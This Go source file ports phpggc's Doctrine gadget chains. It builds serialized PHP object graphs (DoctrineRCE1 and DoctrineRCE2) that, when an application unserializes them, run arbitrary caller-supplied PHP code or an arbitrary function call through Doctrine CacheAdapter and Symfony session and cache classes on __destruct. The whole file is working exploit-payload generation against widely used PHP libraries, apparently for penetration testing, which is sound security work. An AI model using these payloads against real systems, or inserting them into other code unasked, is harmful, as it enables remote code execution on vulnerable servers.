package php

// This file ports the gadget chains in phpggc/gadgetchains/Doctrine/.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. See README.md for the catalog.

// DoctrineRCE1 builds the Doctrine 1.5.1-2.7.2 PHPCode chain by cfreal:
// top-level array with CacheAdapter entries at keys 1000 and 2000 that
// fire on Symfony MockFileSessionStorage hash collision through
// MetadataBag. Wraps the code in <?php ... ?>. Vector: __destruct.
func DoctrineRCE1(code string) []byte {
	wrapped := renderTemplate("wrap_plain", code)

	mockSession := Object(
		phpClass("Symfony.SessionMockFileSessionStorage"),
		Pub(phpProp("started"), Bool(true)),
		Pub(phpProp("savePath"), Str(phpLiteral("/tmp"))),
		Pub(phpProp("id"), Str(phpLiteral("aaa"))),
		Pub(phpProp("data"), ArrayOf(Entry(Int(0), Str(wrapped)))),
		Pub(phpProp("metadataBag"), Object(
			phpClass("Symfony.SessionMetadataBag"),
			Pub(phpProp("storageKey"), Str(phpLiteral("a"))),
		)),
	)
	firstAdapter := Object(
		phpClass("Doctrine.CacheAdapter"),
		Pub(phpProp("deferredItems"), ArrayOf(
			Entry(Int(0), Object(
				phpClass("Doctrine.TypedCacheItem"),
				Pub(phpProp("expiry"), Int(99999999999999999)),
				Pub(phpProp("value"), Str(phpProp("test"))),
			)),
		)),
		Pub(phpProp("loader"), Int(1)),
		Pub(phpProp("cache"), mockSession),
	)
	secondAdapter := Object(
		phpClass("Doctrine.CacheAdapter"),
		Pub(phpProp("deferredItems"), ArrayOf(
			Entry(Int(0), Object(
				phpClass("Doctrine.TypedCacheItem"),
				Pub(phpProp("expiry"), Int(0)),
				Pub(phpProp("value"), Str(phpProp("test"))),
			)),
		)),
		Pub(phpProp("loader"), Int(1)),
		Pub(phpProp("cache"), Object(
			phpClass("Symfony.CachePhpArrayAdapter"),
			Pub(phpProp("file"), Str(phpLiteral("/tmp/aaa.mocksess"))),
		)),
	)

	return Dump(ArrayOf(
		Entry(Int(1000), firstAdapter),
		Entry(Int(1000), Int(1)),
		Entry(Int(2000), secondAdapter),
		Entry(Int(2000), Int(1)),
	))
}

// DoctrineRCE2 builds the Doctrine 1.11.0-2.3.2 chain by Synacktiv:
// CacheAdapter::__destruct flushes deferred items through a RedisProxy
// initializer that resolves to function(parameter) via the Symfony
// SchemaAssetsFilterManager. Vector: __destruct.
func DoctrineRCE2(function, parameter string) []byte {
	redis := Object(
		phpClass("Symfony.CacheRedisProxy"),
		Pub(phpProp("redis"), Str(parameter)),
		Pub(phpProp("initializer"), Object(
			phpClass("Doctrine.SchemaAssetsFilterManager"),
			Pub(phpProp("schemaAssetFilters"), ArrayOf(Entry(Int(0), Str(function)))),
		)),
	)

	return Dump(Object(
		phpClass("Doctrine.CacheAdapter"),
		Pub(phpProp("deferredItems"), ArrayOf(Entry(Int(0), redis))),
		Pub(phpProp("loader"), Int(1)),
	))
}
